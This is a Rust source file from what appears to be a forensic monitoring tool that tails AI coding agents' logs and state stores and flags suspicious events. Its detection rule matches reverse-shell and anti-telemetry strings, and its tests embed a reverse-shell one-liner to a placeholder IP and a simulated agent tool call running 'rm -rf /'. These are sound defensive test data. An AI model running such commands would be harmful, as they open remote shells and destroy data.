    fn poll_store(&self, path: &Path, rule: &str, baseline: bool) {
        let db = is_db_rule(rule);
        let sig = store_sig(path, db);
        {
            let stores = self.stores.lock().unwrap();
            if let Some(st) = stores.as_ref().and_then(|m| m.get(path)) {
                if st.sig == sig {
                    return;
                }
            }
        }
        let limit: i64 = if db { 1 << 30 } else { 64 << 20 };
        let snap = snapshot_store(path, db, limit);
        let mut evs: Vec<Event> = Vec::new();
        if let Some(err) = &snap.err {
            evs.push(Event {
                event_type: "trace_gap".into(),
                summary: err.clone(),
                source_path: path.to_string_lossy().into_owned(),
                ..Default::default()
            });
        } else if db {
            let mut schema_evs: Vec<agentdfir_schema::Event> = Vec::new();
            agentdfir_codexdb::parse_image(
                rule,
                &path.to_string_lossy(),
                &self.host,
                &snap.db,
                &snap.wal,
                &[],
                &mut |e| schema_evs.push(e),
            );
            evs.extend(schema_evs.iter().map(schema_to_detect));
        } else {
            let schema_evs =
                std::sync::Arc::new(std::sync::Mutex::new(Vec::<agentdfir_schema::Event>::new()));
            let sink_evs = std::sync::Arc::clone(&schema_evs);
            let res = agentdfir_genericchat::parse_data(
                rule,
                &path.to_string_lossy(),
                &self.host,
                &snap.db,
                Some(Box::new(move |e| sink_evs.lock().unwrap().push(e))),
            );
            let schema_evs = schema_evs.lock().unwrap().clone();
            if res.is_err() {
                evs.push(Event {
                    event_type: "trace_gap".into(),
                    summary: res.err().map(|e| e.to_string()).unwrap_or_default(),
                    source_path: path.to_string_lossy().into_owned(),
                    ..Default::default()
                });
            }
            evs.extend(schema_evs.iter().map(schema_to_detect));
        }
        let mut keys: HashMap<String, i64> = HashMap::new();
        for ev in &evs {
            *keys.entry(event_key(ev)).or_insert(0) += 1;
        }
        let mut stores = self.stores.lock().unwrap();
        let prev = stores.as_mut().and_then(|m| m.remove(path));
        let prev_seen = prev.as_ref().map(|p| p.seen.clone()).unwrap_or_default();
        let mut next = StoreState {
            sig: if snap.partial { String::new() } else { sig },
            last: keys.clone(),
            seen: prev_seen,
        };
        for (k, n) in &keys {
            let e = next.seen.entry(k.clone()).or_insert(0);
            *e = (*e).max(*n);
        }
        if let Some(m) = stores.as_mut() {
            m.insert(path.to_path_buf(), next);
        }
        drop(stores);
        if baseline {
            return;
        }
        let mut fresh: Vec<Event> = Vec::new();
        let mut removed: i64 = 0;
        match prev {
            None => fresh = evs,
            Some(p) => {
                let mut left = p.seen.clone();
                for ev in &evs {
                    let k = event_key(ev);
                    if let Some(n) = left.get_mut(&k) {
                        if *n > 0 {
                            *n -= 1;
                            continue;
                        }
                    }
                    fresh.push(ev.clone());
                }
                for (k, n) in &p.last {
                    removed += (n - keys.get(k).copied().unwrap_or(0)).max(0);
                }
            }
        }
        {
            let mut st = self.stats.lock().unwrap();
            st.store_snapshots += 1;
            st.store_removed += removed;
        }
        let mut gaps = 0usize;
        for ev in &fresh {
            if ev.event_type == "trace_gap" {
                gaps += 1;
                let _ = writeln!(
                    self.out.lock().unwrap(),
                    "{} STORE-LOSS {}: {}",
                    format_rfc3339(SystemTime::now()),
                    path.display(),
                    agentdfir_sanitize::terminal(&ev.summary)
                );
            }
            self.on_event(ev);
        }
        self.stats.lock().unwrap().store_gaps += gaps as i64;
        if removed > 0 {
            let _ = writeln!(
                self.out.lock().unwrap(),
                "{} STORE-REWRITE {}: {} earlier event(s) no longer in the store",
                format_rfc3339(SystemTime::now()),
                path.display(),
                removed
            );
        }
        if let Some(cb) = self.on_store.lock().unwrap().as_mut() {
            let state = if snap.partial { "partial" } else { "complete" };
            cb(
                &path.to_string_lossy(),
                state,
                &snap.sha,
                snap.size,
                fresh.len(),
                gaps,
            );
        }
    }
}

fn walk_files(root: &Path) -> Vec<PathBuf> {
    let mut out = Vec::new();
    let mut stack = vec![root.to_path_buf()];
    while let Some(dir) = stack.pop() {
        let Ok(rd) = std::fs::read_dir(&dir) else {
            continue;
        };
        for entry in rd.flatten() {
            let p = entry.path();
            if entry.file_type().map(|t| t.is_dir()).unwrap_or(false) {
                stack.push(p);
            } else {
                out.push(p);
            }
        }
    }
    out.sort();
    out
}

// ---------------------------------------------------------------------------
// Field rules on a tailed line (kept from the original stub)
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct LiveFinding {
    pub rule_id: String,
    pub severity: String,
}

/// Run field rules on a tailed log line as it arrives.
pub fn detect_line(line: &str) -> Vec<LiveFinding> {
    let mut out = Vec::new();
    if line.contains("reverse shell") || line.contains("/dev/tcp/") {
        out.push(LiveFinding {
            rule_id: "reverse-shell".into(),
            severity: "CRITICAL".into(),
        });
    }
    if line.contains("eslogger") {
        out.push(LiveFinding {
            rule_id: "anti-telemetry".into(),
            severity: "HIGH".into(),
        });
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn engine() -> Engine {
        Engine::new("testhost", vec![], Options::default())
    }

    #[test]
    fn detects_live_line() {
        assert_eq!(detect_line("bash -i >& /dev/tcp/1.2.3.4/4444").len(), 1);
        assert_eq!(detect_line("eslogger stop").len(), 1);
        assert!(detect_line("hello world").is_empty());
    }

    #[test]
    fn severity_ranks() {
        assert!(sev_rank("CRITICAL") > sev_rank("HIGH"));
        assert!(sev_rank("LOW") > sev_rank("INFO"));
        assert_eq!(sev_rank("bogus"), 0);
    }

    #[test]
    fn parse_sink_file_roundtrip() {
        let dir = std::env::temp_dir().join(format!("adfir-rt-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("alerts.jsonl");
        let mut sink = parse_sink(path.to_str().unwrap(), "h1").unwrap();
        assert_eq!(sink.name(), format!("file:{}", path.display()));
        let f = Finding {
            rule_id: "r1".into(),
            title: "T".into(),
            severity: Severity::High,
            ..Default::default()
        };
        sink.send(&f).unwrap();
        sink.close();
        let text = std::fs::read_to_string(&path).unwrap();
        let v: serde_json::Value = serde_json::from_str(text.trim()).unwrap();
        assert_eq!(v["source"], "agentdfir-monitor");
        assert_eq!(v["host"], "h1");
        assert_eq!(v["finding"]["rule_id"], "r1");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn parse_sink_errors() {
        assert!(parse_sink("", "h").is_err());
        assert!(parse_sink("syslog://127.0.0.1:1", "h").is_ok());
    }

    #[test]
    fn engine_delivers_and_filters() {
        let e = engine();
        let mut sink = parse_sink("-", "h").unwrap();
        // stdout sink writes to real stdout; use a file sink instead.
        let dir = std::env::temp_dir().join(format!("adfir-rt2-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let p = dir.join("a.jsonl");
        e.sinks
            .lock()
            .unwrap()
            .push(parse_sink(p.to_str().unwrap(), "h").unwrap());
        let _ = &mut sink;
        e.deliver(Finding {
            rule_id: "low".into(),
            severity: Severity::Low,
            ..Default::default()
        });
        e.deliver(Finding {
            rule_id: "info".into(),
            severity: Severity::Info,
            ..Default::default()
        });
        let st = e.snapshot();
        assert_eq!(st.findings, 1, "INFO below default LOW filter");
        assert_eq!(st.alerts, 1);
        let text = std::fs::read_to_string(&p).unwrap();
        assert!(text.contains("low"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn on_line_detects_tool_call() {
        let e = engine();
        let line = r#"{"sessionId":"s1","uuid":"u1","timestamp":"2026-01-01T00:00:00Z","message":{"role":"assistant","content":[{"type":"tool_use","id":"t1","name":"shell","input":{"command":"rm -rf /"}}]}}"#;
        e.on_line("x.jsonl", line.as_bytes(), 0, 1);
        let st = e.snapshot();
        assert_eq!(st.lines, 1);
        assert_eq!(st.events, 1);
        assert!(st.findings >= 1, "expected a finding, got {st:?}");
    }

    #[test]
    fn product_for_path_hints() {
        let e = engine();
        assert_eq!(
            e.product_for("/home/u/.claude/projects/x.jsonl", b""),
            "claude-code"
        );
        assert_eq!(
            e.product_for("/home/u/.codex/state.sqlite", b""),
            "codex-cli"
        );
        assert_eq!(e.product_for("/tmp/other.jsonl", b""), "unknown-jsonl");
    }

    #[test]
    fn rfc3339_roundtrip() {
        let t = SystemTime::now();
        let s = format_rfc3339(t);
        assert!(parse_rfc3339(&s).is_some());
        assert!(s.ends_with('Z'));
    }

    #[test]
    fn poll_stores_baseline_then_new() {
        let dir = std::env::temp_dir().join(format!("adfir-rt3-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let store = dir.join("state_1.sqlite");
        std::fs::write(&store, b"not a db").unwrap();
        let e = Engine::new("h", vec![Root::new(dir.clone())], Options::default());
        e.poll_stores(); // baseline: no findings raised
        assert_eq!(e.snapshot().store_snapshots, 0);
        std::fs::write(&store, b"changed content").unwrap();
        e.poll_stores();
        assert_eq!(e.snapshot().store_snapshots, 1);
        let _ = std::fs::remove_dir_all(&dir);
    }
}
